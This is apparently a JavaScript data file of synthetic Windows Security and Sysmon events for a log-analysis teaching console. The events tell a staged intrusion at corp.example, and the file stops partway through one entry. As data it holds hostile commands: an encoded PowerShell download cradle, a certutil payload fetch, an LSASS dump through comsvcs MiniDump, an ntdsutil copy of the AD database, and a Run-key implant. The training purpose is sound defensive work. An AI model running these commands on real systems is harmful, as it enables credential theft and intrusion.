/* Windows Security and Sysmon events for the Windows-logs lessons. Synthetic, written for this console.
   They follow the lab's story (the same hosts, users, times and documentation IPs as the lab tables)
   and agree with the lab tables wherever both describe the same moment. A few moments appear only
   here: the Kerberoasting, the svc-backup logon and the adm-tmp account on DC01, the LSASS dump on
   WS-GRACE01 and the Run key on WS-BOB01. Internal addresses are private 10.20.x.x addresses,
   external ones come from RFC 5737, and the domain is corp.example.
   The event layout (System header, EventData field names, value formats) follows the real Windows
   and Sysmon schemas; header values such as Version and Task are representative, not captured.
   Everything here is data. The page renders it with textContent and never runs or evaluates it. */
(function () {
  "use strict";

  const DOMAIN = "CORP", REALM = "CORP.EXAMPLE", DNS = "corp.example";
  const fqdn = (host) => host + "." + DNS;
  const IP = { "DC01": "10.20.0.10", "SRV-FILE01": "10.20.0.20", "SRV-APP01": "10.20.0.21",
    "WS-ALICE01": "10.20.1.11", "WS-BOB01": "10.20.1.12", "WS-CAROL01": "10.20.1.13", "WS-DAN01": "10.20.1.14",
    "WS-ERIN01": "10.20.1.15", "WS-FRANK01": "10.20.1.16", "WS-GRACE01": "10.20.1.17", "WS-HENRY01": "10.20.1.18",
    "WS-IVY01": "10.20.1.19", "WS-JACK01": "10.20.1.20" };

  // A made-up domain SID: obviously synthetic, shaped like the real thing.
  const DOMAIN_SID = "S-1-5-21-2025111601-3141592653-1618033988";
  const RID = { "alice.nguyen": 1101, "bob.okafor": 1102, "carol.silva": 1103, "dan.kowalski": 1104, "erin.tanaka": 1105,
    "frank.mensah": 1106, "grace.lee": 1107, "henry.adams": 1108, "ivy.patel": 1109, "jack.moreau": 1110,
    "svc-sql": 1601, "svc-backup": 1602, "svc-web": 1603, "svc-print": 1604, "adm-tmp": 2107,
    "WS-ALICE01$": 1201, "WS-BOB01$": 1202, "WS-DAN01$": 1204, "SRV-APP01$": 1302, "SRV-FILE01$": 1301 };
  const sid = (user) => user === "SYSTEM" ? "S-1-5-18" : DOMAIN_SID + "-" + RID[user];

  /* deterministic hex from a string (FNV-1a), for GUIDs and import hashes */
  function hex(seed, n) {
    let out = "", i = 0;
    while (out.length < n) {
      let x = 0x811c9dc5;
      for (const ch of seed + "#" + i) { x ^= ch.charCodeAt(0); x = Math.imul(x, 0x01000193) >>> 0; }
      out += x.toString(16).padStart(8, "0"); i++;
    }
    return out.slice(0, n);
  }
  const guid = (seed) => { const x = hex(seed, 32); return `{${x.slice(0, 8)}-${x.slice(8, 12)}-${x.slice(12, 16)}-${x.slice(16, 20)}-${x.slice(20, 32)}}`; };
  const pguid = (host, pid, t) => { const x = hex(host + pid + t, 24); return `{${hex(host, 8)}-${x.slice(0, 4)}-${x.slice(4, 8)}-${x.slice(8, 12)}-${x.slice(12, 24)}}`; };
  const hx = (n) => "0x" + n.toString(16);

  const PROVIDERS = {
    Security: { name: "Microsoft-Windows-Security-Auditing", guid: "{54849625-5478-4994-a5ba-3e3b0328c30d}", channel: "Security" },
    Eventlog: { name: "Microsoft-Windows-Eventlog", guid: "{fc65ddd8-d6ef-4962-83d5-6e5cfe9ce148}", channel: "Security" },
    Sysmon: { name: "Microsoft-Windows-Sysmon", guid: "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}", channel: "Microsoft-Windows-Sysmon/Operational" },
  };
  const HEAD = { // version, task, level, keywords
    4624: [2, 12544, 0, "0x8020000000000000"], 4625: [0, 12544, 0, "0x8010000000000000"], 4672: [0, 12548, 0, "0x8020000000000000"],
    4688: [2, 13312, 0, "0x8020000000000000"], 4720: [0, 13824, 0, "0x8020000000000000"], 4732: [0, 13826, 0, "0x8020000000000000"],
    4768: [0, 14339, 0, "0x8020000000000000"], 4769: [0, 14337, 0, "0x8020000000000000"], 1102: [1, 104, 4, "0x4020000000000000"],
    1: [5, 1, 4, "0x8000000000000000"], 3: [5, 3, 4, "0x8000000000000000"], 10: [3, 10, 4, "0x8000000000000000"],
    11: [2, 11, 4, "0x8000000000000000"], 13: [2, 13, 4, "0x8000000000000000"],
  };

  /* ---------------- builders: one per event ID ---------------- */
  const E = [];
  const add = (prov, id, t, host, data, extra) => E.push(Object.assign({ prov, id, t, host, data }, extra || {}));
  const LT_PROC = { 2: ["User32 ", "Negotiate"], 3: ["Kerberos", "Kerberos"], 5: ["Advapi  ", "Negotiate"], 7: ["User32 ", "Negotiate"], 10: ["User32 ", "Negotiate"] };

  function logon(t, host, user, type, o) {
    o = o || {};
    const [lp, pkg] = o.ntlm ? ["NtLmSsp ", "NTLM"] : LT_PROC[type];
    const local = type === 2 || type === 7;
    const machine = user.endsWith("$");
    add("Security", 4624, t, host, {
      SubjectUserSid: type === 3 ? "S-1-0-0" : "S-1-5-18", SubjectUserName: type === 3 ? "-" : host + "$", SubjectDomainName: type === 3 ? "-" : DOMAIN,
      SubjectLogonId: type === 3 ? "0x0" : "0x3e7",
      TargetUserSid: sid(user), TargetUserName: user, TargetDomainName: user === "SYSTEM" ? "NT AUTHORITY" : DOMAIN, TargetLogonId: o.lid,
      LogonType: String(type), LogonProcessName: lp, AuthenticationPackageName: pkg,
      WorkstationName: o.ntlm ? o.from : (type === 10 || local) ? host : "-",
      LogonGuid: o.ntlm || type === 5 ? "{00000000-0000-0000-0000-000000000000}" : guid("logon" + host + user + t),
      TransmittedServices: "-", LmPackageName: o.ntlm ? "NTLM V2" : "-", KeyLength: o.ntlm ? "128" : "0",
      ProcessId: type === 3 ? "0x0" : type === 5 ? "0x2a8" : "0x6b4",
      ProcessName: type === 3 ? "-" : type === 5 ? "C:\\Windows\\System32\\services.exe" : "C:\\Windows\\System32\\svchost.exe",
      IpAddress: type === 5 ? "-" : local ? "127.0.0.1" : IP[o.from] || o.from, IpPort: type === 5 ? "-" : local ? "0" : String(o.port || 0),
      ImpersonationLevel: "%%1833", RestrictedAdminMode: type === 10 ? "%%1843" : "-", TargetOutboundUserName: "-", TargetOutboundDomainName: "-",
      VirtualAccount: "%%1843", TargetLinkedLogonId: "0x0", ElevatedToken: o.admin || user === "SYSTEM" || machine ? "%%1842" : "%%1843",
    });
  }
  function failed(t, host, user, type, sub, o) {
    o = o || {};
    const [lp, pkg] = o.ntlm ? ["NtLmSsp ", "NTLM"] : LT_PROC[type];
    const local = type === 2;
    add("Security", 4625, t, host, {
      SubjectUserSid: local ? "S-1-5-18" : "S-1-0-0", SubjectUserName: local ? host + "$" : "-", SubjectDomainName: local ? DOMAIN : "-", SubjectLogonId: local ? "0x3e7" : "0x0",
      TargetUserSid: "S-1-0-0", TargetUserName: user, TargetDomainName: DOMAIN,
      Status: "0xc000006d", FailureReason: "%%2313", SubStatus: sub,
      LogonType: String(type), LogonProcessName: lp, AuthenticationPackageName: pkg,
      WorkstationName: o.ntlm ? o.from : host, TransmittedServices: "-", LmPackageName: "-", KeyLength: "0",
      ProcessId: local ? "0x6b4" : "0x0", ProcessName: local ? "C:\\Windows\\System32\\svchost.exe" : "-",
      IpAddress: local ? "127.0.0.1" : IP[o.from], IpPort: local ? "0" : String(o.port || 0),
    });
  }
  const ADMIN_PRIVS = ["SeSecurityPrivilege", "SeBackupPrivilege", "SeRestorePrivilege", "SeTakeOwnershipPrivilege", "SeDebugPrivilege",
    "SeSystemEnvironmentPrivilege", "SeLoadDriverPrivilege", "SeImpersonatePrivilege", "SeDelegateSessionUserImpersonatePrivilege", "SeEnableDelegationPrivilege"];
  function special(t, host, user, lid) {
    add("Security", 4672, t, host, { SubjectUserSid: sid(user), SubjectUserName: user, SubjectDomainName: DOMAIN, SubjectLogonId: lid,
      PrivilegeList: ADMIN_PRIVS.join("\n\t\t\t") });
  }
  function proc4688(t, host, user, lid, pid, image, cmd, ppid, parent, o) {
    o = o || {};
    add("Security", 4688, t, host, {
      SubjectUserSid: sid(user), SubjectUserName: user, SubjectDomainName: DOMAIN, SubjectLogonId: lid,
      NewProcessId: hx(pid), NewProcessName: image, TokenElevationType: o.elevated ? "%%1937" : "%%1938", ProcessId: hx(ppid),
      CommandLine: cmd, TargetUserSid: "S-1-0-0", TargetUserName: "-", TargetDomainName: "-", TargetLogonId: "0x0",
      ParentProcessName: parent, MandatoryLabel: o.elevated ? "S-1-16-12288" : "S-1-16-8192",
    });
  }
  function tgt(t, user, from, enc) {
    add("Security", 4768, t, "DC01", { TargetUserName: user, TargetDomainName: REALM, TargetSid: sid(user), ServiceName: "krbtgt",
      ServiceSid: DOMAIN_SID + "-502", TicketOptions: "0x40810010", Status: "0x0", TicketEncryptionType: enc, PreAuthType: "2",
      IpAddress: "::ffff:" + IP[from], IpPort: String(49000 + (parseInt(hex(t, 3), 16) % 9000)), CertIssuerName: "", CertSerialNumber: "", CertThumbprint: "" });
  }
  function tgs(t, user, service, from, enc) {
    const machineSvc = service.endsWith("$");
    add("Security", 4769, t, "DC01", { TargetUserName: user + "@" + REALM, TargetDomainName: REALM, ServiceName: service,
      ServiceSid: machineSvc ? DOMAIN_SID + "-" + RID[service] : sid(service), TicketOptions: enc === "0x17" ? "0x40810000" : "0x40810010",
      TicketEncryptionType: enc, IpAddress: "::ffff:" + IP[from], IpPort: String(49000 + (parseInt(hex(t + service, 3), 16) % 9000)), Status: "0x0",
      LogonGuid: guid("tgs" + user + t), TransmittedServices: "-" });
  }
  function created(t, by, lid, user) {
    add("Security", 4720, t, "DC01", { TargetUserName: user, TargetDomainName: DOMAIN, TargetSid: sid(user),
      SubjectUserSid: sid(by), SubjectUserName: by, SubjectDomainName: DOMAIN, SubjectLogonId: lid, PrivilegeList: "-",
      SamAccountName: user, DisplayName: "%%1793", UserPrincipalName: "-", HomeDirectory: "%%1793", HomePath: "%%1793",
      ScriptPath: "%%1793", ProfilePath: "%%1793", UserWorkstations: "%%1793", PasswordLastSet: "%%1794", AccountExpires: "%%1794",
      PrimaryGroupId: "513", AllowedToDelegateTo: "-", OldUacValue: "0x0", NewUacValue: "0x15", UserAccountControl: "\n\t\t%%2080\n\t\t%%2082\n\t\t%%2084",
      UserParameters: "%%1793", SidHistory: "-", LogonHours: "%%1797" });
  }
  function addedToGroup(t, by, lid, member, group, gsid) {
    add("Security", 4732, t, "DC01", { MemberName: `CN=${member},CN=Users,DC=corp,DC=example`, MemberSid: sid(member),
      TargetUserName: group, TargetDomainName: "Builtin", TargetSid: gsid,
      SubjectUserSid: sid(by), SubjectUserName: by, SubjectDomainName: DOMAIN, SubjectLogonId: lid, PrivilegeList: "-" });
  }
  function cleared(t, host, user, lid) {
    add("Eventlog", 1102, t, host, { SubjectUserSid: sid(user), SubjectUserName: user, SubjectDomainName: DOMAIN, SubjectLogonId: lid }, { userData: "LogFileCleared" });
  }

  /* Sysmon. Image metadata is what the PE version resource would say; "-" means the file has none. */
  const META = {
    "cmd.exe": ["10.0.19041.4355 (WinBuild.160101.0800)", "Windows Command Processor", "Microsoft Windows Operating System", "Microsoft Corporation", "Cmd.Exe"],
    "certutil.exe": ["10.0.19041.4355 (WinBuild.160101.0800)", "CertUtil.exe", "Microsoft Windows Operating System", "Microsoft Corporation", "CertUtil.exe"],
    "powershell.exe": ["10.0.19041.3996 (WinBuild.160101.0800)", "Windows PowerShell", "Microsoft Windows Operating System", "Microsoft Corporation", "PowerShell.EXE"],
    "rundll32.exe": ["10.0.19041.3636 (WinBuild.160101.0800)", "Windows host process (Rundll32)", "Microsoft Windows Operating System", "Microsoft Corporation", "RUNDLL32.EXE"],
    "ntdsutil.exe": ["10.0.20348.2340 (WinBuild.160101.0800)", "NT5DS", "Microsoft Windows Operating System", "Microsoft Corporation", "ntdsutil.exe"],
    "EXCEL.EXE": ["16.0.17928.20156", "Microsoft Excel", "Microsoft Office", "Microsoft Corporation", "Excel.exe"],
    "WINWORD.EXE": ["16.0.17928.20156", "Microsoft Word", "Microsoft Office", "Microsoft Corporation", "WinWord.exe"],
    "control.exe": ["10.0.19041.1 (WinBuild.160101.0800)", "Windows Control Panel", "Microsoft Windows Operating System", "Microsoft Corporation", "CONTROL.EXE"],
    "updater.exe": ["-", "-", "-", "-", "-"],
  };
  const base = (p) => p.split("\\").pop();
  const utc = (t) => t.replace("T", " ").replace("Z", "");
  const PROCS = {}; // host|pid -> { guid, image, cmd, user }
  function s1(t, host, p) {
    const par = PROCS[host + "|" + p.ppid];
    const g = pguid(host, p.pid, t); PROCS[host + "|" + p.pid] = { guid: g, image: p.image, cmd: p.cmd, user: p.user };
    const m = META[base(p.image)];
    add("Sysmon", 1, t, host, {
      RuleName: p.rule || "-", UtcTime: utc(t), ProcessGuid: g, ProcessId: String(p.pid), Image: p.image,
      FileVersion: m[0], Description: m[1], Product: m[2], Company: m[3], OriginalFileName: m[4],
      CommandLine: p.cmd, CurrentDirectory: p.cwd, User: DOMAIN + "\\" + p.user, LogonGuid: guid("lg" + host + p.user), LogonId: p.lid,
      TerminalSessionId: p.session || "1", IntegrityLevel: p.integrity || "Medium",
      Hashes: "SHA256=" + p.sha256.toUpperCase() + ",IMPHASH=" + hex("imp" + base(p.image), 32).toUpperCase(),
      ParentProcessGuid: par ? par.guid : pguid(host, p.ppid, "parent" + t), ParentProcessId: String(p.ppid),
      ParentImage: par ? par.image : p.parentImage, ParentCommandLine: par ? par.cmd : p.parentCmd, ParentUser: DOMAIN + "\\" + p.user });
  }
  const procOf = (host, pid) => PROCS[host + "|" + pid] || { guid: pguid(host, pid, "boot"), image: "", user: "" };
  function s3(t, host, pid, image, user, dst, dport, sport) {
    const p = procOf(host, pid);
    add("Sysmon", 3, t, host, { RuleName: "-", UtcTime: utc(t), ProcessGuid: p.guid, ProcessId: String(pid), Image: image, User: DOMAIN + "\\" + user,
      Protocol: "tcp", Initiated: "true", SourceIsIpv6: "false", SourceIp: IP[host], SourceHostname: fqdn(host), SourcePort: String(sport), SourcePortName: "-",
      DestinationIsIpv6: "false", DestinationIp: dst, DestinationHostname: "-", DestinationPort: String(dport), DestinationPortName: dport === 443 ? "https" : dport === 80 ? "http" : "-" });
  }
  function s10(t, host, src, srcPid, user, access, trace, rule) {
    add("Sysmon", 10, t, host, { RuleName: rule || "-", UtcTime: utc(t), SourceProcessGUID: procOf(host, srcPid).guid, SourceProcessId: String(srcPid),
      SourceThreadId: String(srcPid + 1188), SourceImage: src, TargetProcessGUID: pguid(host, 724, "lsass"), TargetProcessId: "724",
      TargetImage: "C:\\Windows\\system32\\lsass.exe", GrantedAccess: access, CallTrace: trace, SourceUser: user, TargetUser: "NT AUTHORITY\\SYSTEM" });
  }
  function s11(t, host, pid, image, user, file) {
    add("Sysmon", 11, t, host, { RuleName: "-", UtcTime: utc(t), ProcessGuid: procOf(host, pid).guid, ProcessId: String(pid), Image: image,
      TargetFilename: file, CreationUtcTime: utc(t), User: user });
  }
  function s13(t, host, pid, image, user, key, details, rule) {
    add("Sysmon", 13, t, host, { RuleName: rule || "-", EventType: "SetValue", UtcTime: utc(t), ProcessGuid: procOf(host, pid).guid, ProcessId: String(pid),
      Image: image, TargetObject: key, Details: details, User: user });
  }

  /* ---------------- the events, in story order ---------------- */
  const SYS32 = "C:\\Windows\\System32\\";
  const EXPLORER = "C:\\Windows\\explorer.exe";
  const DEFENDER = "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe";
  const DEF_TRACE = "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\mpsvc.dll+1b0a7e";

  // Monday 16 November: an ordinary morning, then alice's phishing document and grace's implant
  tgt("2026-11-16T08:01:11.204Z", "alice.nguyen", "WS-ALICE01", "0x12");
  logon("2026-11-16T08:01:12.481Z", "WS-ALICE01", "alice.nguyen", 2, { lid: "0x2d4f1a" });
  tgs("2026-11-16T08:02:29.913Z", "alice.nguyen", "SRV-FILE01$", "WS-ALICE01", "0x12");
  logon("2026-11-16T08:02:30.120Z", "SRV-FILE01", "alice.nguyen", 3, { lid: "0x5a11c2", from: "WS-ALICE01", port: 51122 });
  failed("2026-11-16T08:05:02.338Z", "WS-HENRY01", "henry.adams", 2, "0xc000006a");
  failed("2026-11-16T08:05:09.871Z", "WS-HENRY01", "henry.adams", 2, "0xc000006a");
  tgt("2026-11-16T08:05:20.016Z", "henry.adams", "WS-HENRY01", "0x12");
  logon("2026-11-16T08:05:20.244Z", "WS-HENRY01", "henry.adams", 2, { lid: "0x31b7e0" });
  tgt("2026-11-16T08:10:03.552Z", "bob.okafor", "WS-BOB01", "0x12");
  logon("2026-11-16T08:10:03.790Z", "WS-BOB01", "bob.okafor", 2, { lid: "0x2b9c41" });
  tgs("2026-11-16T08:15:44.007Z", "bob.okafor", "SRV-FILE01$", "WS-BOB01", "0x12");
  logon("2026-11-16T08:15:44.215Z", "SRV-FILE01", "bob.okafor", 3, { lid: "0x5b02d9", from: "WS-BOB01", port: 50418 });
  logon("2026-11-16T08:30:00.410Z", "SRV-FILE01", "SYSTEM", 5, { lid: "0x3e7" });
  logon("2026-11-16T08:44:12.661Z", "DC01", "WS-ALICE01$", 3, { lid: "0x7f20a1", from: "WS-ALICE01", port: 50211 });
  s10("2026-11-16T09:00:03.118Z", "WS-ALICE01", DEFENDER, 3384, "NT AUTHORITY\\SYSTEM", "0x1000", DEF_TRACE);
  s10("2026-11-16T09:00:05.902Z", "WS-GRACE01", DEFENDER, 3412, "NT AUTHORITY\\SYSTEM", "0x1000", DEF_TRACE);
  tgs("2026-11-16T09:29:58.733Z", "grace.lee", "SRV-APP01$", "WS-GRACE01", "0x12");
  logon("2026-11-16T09:30:00.902Z", "SRV-APP01", "grace.lee", 10, { lid: "0x6c33f8", from: "WS-GRACE01", port: 52230, admin: true });
  special("2026-11-16T09:30:00.903Z", "SRV-APP01", "grace.lee", "0x6c33f8");
  s1("2026-11-16T10:19:31.400Z", "WS-ALICE01", { pid: 7212, ppid: 4120, image: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    cmd: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\alice.nguyen\\Downloads\\Q4_bonus_review.docm\" /o \"\"",
    cwd: "C:\\Users\\alice.nguyen\\Documents\\", user: "alice.nguyen", lid: "0x2d4f1a", sha256: hex("winword", 64),
    parentImage: EXPLORER, parentCmd: "C:\\Windows\\Explorer.EXE" });
  const ALICE_PS = "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA4ADgALwBzADEAJwApAA==";
  s1("2026-11-16T10:20:00.512Z", "WS-ALICE01", { pid: 8840, ppid: 7212, image: SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", cmd: ALICE_PS,
    cwd: "C:\\Users\\alice.nguyen\\Documents\\", user: "alice.nguyen", lid: "0x2d4f1a", sha256: "ef7e5878a256fe0dabe79aa4a7ed4d1873db0c5e28ac99ea32683291925e3c42",
    rule: "technique_id=T1059.001,technique_name=PowerShell" });
  proc4688("2026-11-16T10:20:00.515Z", "WS-ALICE01", "alice.nguyen", "0x2d4f1a", 8840, SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", ALICE_PS, 7212,
    "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE");
  tgs("2026-11-16T11:39:51.268Z", "ivy.patel", "SRV-APP01$", "WS-IVY01", "0x12");
  logon("2026-11-16T11:40:02.055Z", "SRV-APP01", "ivy.patel", 10, { lid: "0x6e0b17", from: "WS-IVY01", port: 53311 });
  s1("2026-11-16T12:58:00.377Z", "WS-GRACE01", { pid: 6604, ppid: 4388, image: "C:\\Users\\grace.lee\\AppData\\Local\\Temp\\updater.exe",
    cmd: "C:\\Users\\grace.lee\\AppData\\Local\\Temp\\updater.exe --silent", cwd: "C:\\Users\\grace.lee\\Downloads\\", user: "grace.lee", lid: "0x29e8b3",
    sha256: "6c7fc3c0f0e0effe1f06ca3bbf364c005ead0cea0f955ebc327beeda2ae30509", parentImage: EXPLORER, parentCmd: "C:\\Windows\\Explorer.EXE" });
  s3("2026-11-16T13:00:00.091Z", "WS-GRACE01", 6604, "C:\\Users\\grace.lee\\AppData\\Local\\Temp\\updater.exe", "grace.lee", "203.0.113.77", 443, 51870);
  s3("2026-11-16T13:01:31.144Z", "WS-GRACE01", 6604, "C:\\Users\\grace.lee\\AppData\\Local\\Temp\\updater.exe", "grace.lee", "203.0.113.77", 443, 51871);
  const DUMP = "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 724 C:\\Windows\\Temp\\dbg.dmp full";
  s1("2026-11-16T13:20:15.204Z", "WS-GRACE01", { pid: 9120, ppid: 6604, image: SYS32 + "rundll32.exe", cmd: DUMP, cwd: "C:\\Users\\grace.lee\\Downloads\\",
    user: "grace.lee", lid: "0x29e8c7", integrity: "High", sha256: hex("rundll32", 64), rule: "technique_id=T1218.011,technique_name=Rundll32" });
  proc4688("2026-11-16T13:20:15.207Z", "WS-GRACE01", "grace.lee", "0x29e8c7", 9120, SYS32 + "rundll32.exe", DUMP, 6604,
    "C:\\Users\\grace.lee\\AppData\\Local\\Temp\\updater.exe", { elevated: true });
  s10("2026-11-16T13:20:15.966Z", "WS-GRACE01", SYS32 + "rundll32.exe", 9120, "CORP\\grace.lee", "0x1FFFFF",
    "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\KERNELBASE.dll+2c13e|C:\\Windows\\System32\\comsvcs.dll+3d7a2|C:\\Windows\\System32\\rundll32.exe+3bd4",
    "technique_id=T1003.001,technique_name=LSASS Memory");
  s11("2026-11-16T13:20:17.330Z", "WS-GRACE01", 9120, SYS32 + "rundll32.exe", "CORP\\grace.lee", "C:\\Windows\\Temp\\dbg.dmp");
  s13("2026-11-16T14:00:41.602Z", "WS-HENRY01", 2964, "C:\\Program Files\\Vendor\\vendorupdate.exe", "NT AUTHORITY\\SYSTEM",
    "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\VendorUpdate", "\"C:\\Program Files\\Vendor\\vendorupdate.exe\" /background",
    "technique_id=T1547.001,technique_name=Registry Run Keys / Start Folder");
  s11("2026-11-16T16:16:52.118Z", "WS-BOB01", 5548, "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "CORP\\bob.okafor",
    "C:\\Users\\bob.okafor\\Downloads\\holiday_rota.pdf");

  // Tuesday 17 November: an implant on WS-BOB01, then Kerberoasting from the same machine
  s11("2026-11-17T00:57:41.020Z", "WS-BOB01", 4012, EXPLORER, "CORP\\bob.okafor", "C:\\Users\\bob.okafor\\AppData\\Roaming\\msupd.dll");
  const BOB_DLL = "rundll32.exe C:\\Users\\bob.okafor\\AppData\\Roaming\\msupd.dll,Start";
  s1("2026-11-17T00:58:00.208Z", "WS-BOB01", { pid: 6232, ppid: 4012, image: SYS32 + "rundll32.exe", cmd: BOB_DLL, cwd: "C:\\Users\\bob.okafor\\",
    user: "bob.okafor", lid: "0x2b9c41", sha256: "77d2491b4c4093f2f6e6a1109f38bedc556cedb0ddadad4353608a461aa5c7e6",
    parentImage: EXPLORER, parentCmd: "C:\\Windows\\Explorer.EXE", rule: "technique_id=T1218.011,technique_name=Rundll32" });
  proc4688("2026-11-17T00:58:00.211Z", "WS-BOB01", "bob.okafor", "0x2b9c41", 6232, SYS32 + "rundll32.exe", BOB_DLL, 4012, EXPLORER);
  s13("2026-11-17T00:58:31.477Z", "WS-BOB01", 6232, SYS32 + "rundll32.exe", "CORP\\bob.okafor",
    "HKU\\" + sid("bob.okafor") + "\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\EdgeUpdateCore",
    "rundll32.exe C:\\Users\\bob.okafor\\AppData\\Roaming\\msupd.dll,Start", "technique_id=T1547.001,technique_name=Registry Run Keys / Start Folder");
  s3("2026-11-17T01:00:00.052Z", "WS-BOB01", 6232, SYS32 + "rundll32.exe", "bob.okafor", "203.0.113.88", 443, 52611);
  s3("2026-11-17T01:01:01.310Z", "WS-BOB01", 6232, SYS32 + "rundll32.exe", "bob.okafor", "203.0.113.88", 443, 52614);
  s3("2026-11-17T01:02:00.187Z", "WS-BOB01", 6232, SYS32 + "rundll32.exe", "bob.okafor", "203.0.113.88", 443, 52619);
  s10("2026-11-17T01:05:00.440Z", "WS-BOB01", DEFENDER, 3390, "NT AUTHORITY\\SYSTEM", "0x1000", DEF_TRACE);
  tgt("2026-11-17T01:12:30.611Z", "bob.okafor", "WS-BOB01", "0x12");
  tgs("2026-11-17T01:12:31.208Z", "bob.okafor", "svc-sql", "WS-BOB01", "0x17");
  tgs("2026-11-17T01:12:31.902Z", "bob.okafor", "svc-web", "WS-BOB01", "0x17");
  tgs("2026-11-17T01:12:32.517Z", "bob.okafor", "svc-backup", "WS-BOB01", "0x17");
  tgs("2026-11-17T01:12:33.140Z", "bob.okafor", "svc-print", "WS-BOB01", "0x17");
  s10("2026-11-17T03:00:02.733Z", "SRV-APP01", SYS32 + "wbem\\WmiPrvSE.exe", 2876, "NT AUTHORITY\\NETWORK SERVICE", "0x1410",
    "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\KERNELBASE.dll+2c13e|C:\\Windows\\system32\\wbem\\cimwin32.dll+2a1f3");
  tgs("2026-11-17T03:00:05.020Z", "SRV-APP01$", "svc-sql", "SRV-APP01", "0x17");
  logon("2026-11-17T08:30:15.873Z", "WS-ALICE01", "alice.nguyen", 7, { lid: "0x30a2f4" });
  tgs("2026-11-17T09:15:12.640Z", "henry.adams", "svc-print", "WS-HENRY01", "0x17");
  tgs("2026-11-17T09:20:44.119Z", "dan.kowalski", "svc-web", "WS-DAN01", "0x12");

  // Wednesday 18 November, overnight on DC01: a cracked service account, a new admin, a copied AD database, a cleared log
  failed("2026-11-18T01:21:05.118Z", "DC01", "svc-sql", 3, "0xc000006a", { ntlm: true, from: "WS-BOB01", port: 53104 });
  logon("2026-11-18T01:21:40.118Z", "DC01", "svc-backup", 3, { lid: "0x8a3f21", from: "WS-BOB01", port: 53119, ntlm: true, admin: true });
  special("2026-11-18T01:21:40.119Z", "DC01", "svc-backup", "0x8a3f21");
  created("2026-11-18T01:22:10.455Z", "svc-backup", "0x8a3f21", "adm-tmp");
  addedToGroup("2026-11-18T01:22:41.008Z", "svc-backup", "0x8a3f21", "adm-tmp", "Administrators", "S-1-5-32-544");
  logon("2026-11-18T01:27:55.640Z", "DC01", "adm-tmp", 10, { lid: "0x8b1c04", from: "WS-BOB01", port: 53188, admin: true });
  special("2026-11-18T01:27:55.641Z", "DC01", "adm-tmp", "0x8b1c04");
  s1("2026-11-18T01:29:40.802Z", "DC01", { pid: 5120, ppid: 4870, image: SYS32 + "cmd.exe", cmd: "\"C:\\Windows\\system32\\cmd.exe\" ", cwd: "C:\\Users\\adm-tmp\\",
    user: "adm-tmp", lid: "0x8b1c04", session: "2", integrity: "High", sha256: hex("cmd", 64), parentImage: EXPLORER, parentCmd: "C:\\Windows\\Explorer.EXE" });
  proc4688("2026-11-18T01:29:40.805Z", "DC01", "adm-tmp", "0x8b1c04", 5120, SYS32 + "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\" ", 4870, EXPLORER, { elevated: true });
  const NTDS = "ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\Windows\\Temp\\ntds\" q q";
  s1("2026-11-18T01:30:00.316Z", "DC01", { pid: 6016, ppid: 5120, image: SYS32 + "ntdsutil.exe", cmd: NTDS, cwd: "C:\\Users\\adm-tmp\\",
    user: "adm-tmp", lid: "0x8b1c04", session: "2", integrity: "High", sha256: "00c47a4cf210e377599e15c9ba142329fbe28a2492b4e6b5fa1ae318cb655f2f",
    rule: "technique_id=T1003.003,technique_name=NTDS" });
  proc4688("2026-11-18T01:30:00.319Z", "DC01", "adm-tmp", "0x8b1c04", 6016, SYS32 + "ntdsutil.exe", NTDS, 5120, SYS32 + "cmd.exe", { elevated: true });
  s11("2026-11-18T01:31:22.590Z", "DC01", 6016, SYS32 + "ntdsutil.exe", "CORP\\adm-tmp", "C:\\Windows\\Temp\\ntds\\Active Directory\\ntds.dit");
  s11("2026-11-18T01:31:23.104Z", "DC01", 6016, SYS32 + "ntdsutil.exe", "CORP\\adm-tmp", "C:\\Windows\\Temp\\ntds\\registry\\SYSTEM");
  cleared("2026-11-18T01:36:12.870Z", "DC01", "adm-tmp", "0x8b1c04");

  // Thursday 19 November: a spreadsheet on WS-DAN01 downloads a payload; Control Panel on WS-ERIN01 for contrast
  s1("2026-11-19T09:40:12.633Z", "WS-DAN01", { pid: 7744, ppid: 3996, image: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
    cmd: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\dan.kowalski\\Downloads\\supplier_invoice_1182.xlsm\"",
    cwd: "C:\\Users\\dan.kowalski\\Documents\\", user: "dan.kowalski", lid: "0x2f0d55", sha256: hex("excel", 64), parentImage: EXPLORER, parentCmd: "C:\\Windows\\Explorer.EXE" });
  const DAN_CMD = "cmd.exe /c certutil -urlcache -split -f http://203.0.113.88/a.bin %TEMP%\\a.bin";
  const DAN_CU = "certutil -urlcache -split -f http://203.0.113.88/a.bin C:\\Users\\dan.kowalski\\AppData\\Local\\Temp\\a.bin";
  s1("2026-11-19T09:45:00.104Z", "WS-DAN01", { pid: 8132, ppid: 7744, image: SYS32 + "cmd.exe", cmd: DAN_CMD, cwd: "C:\\Users\\dan.kowalski\\Documents\\",
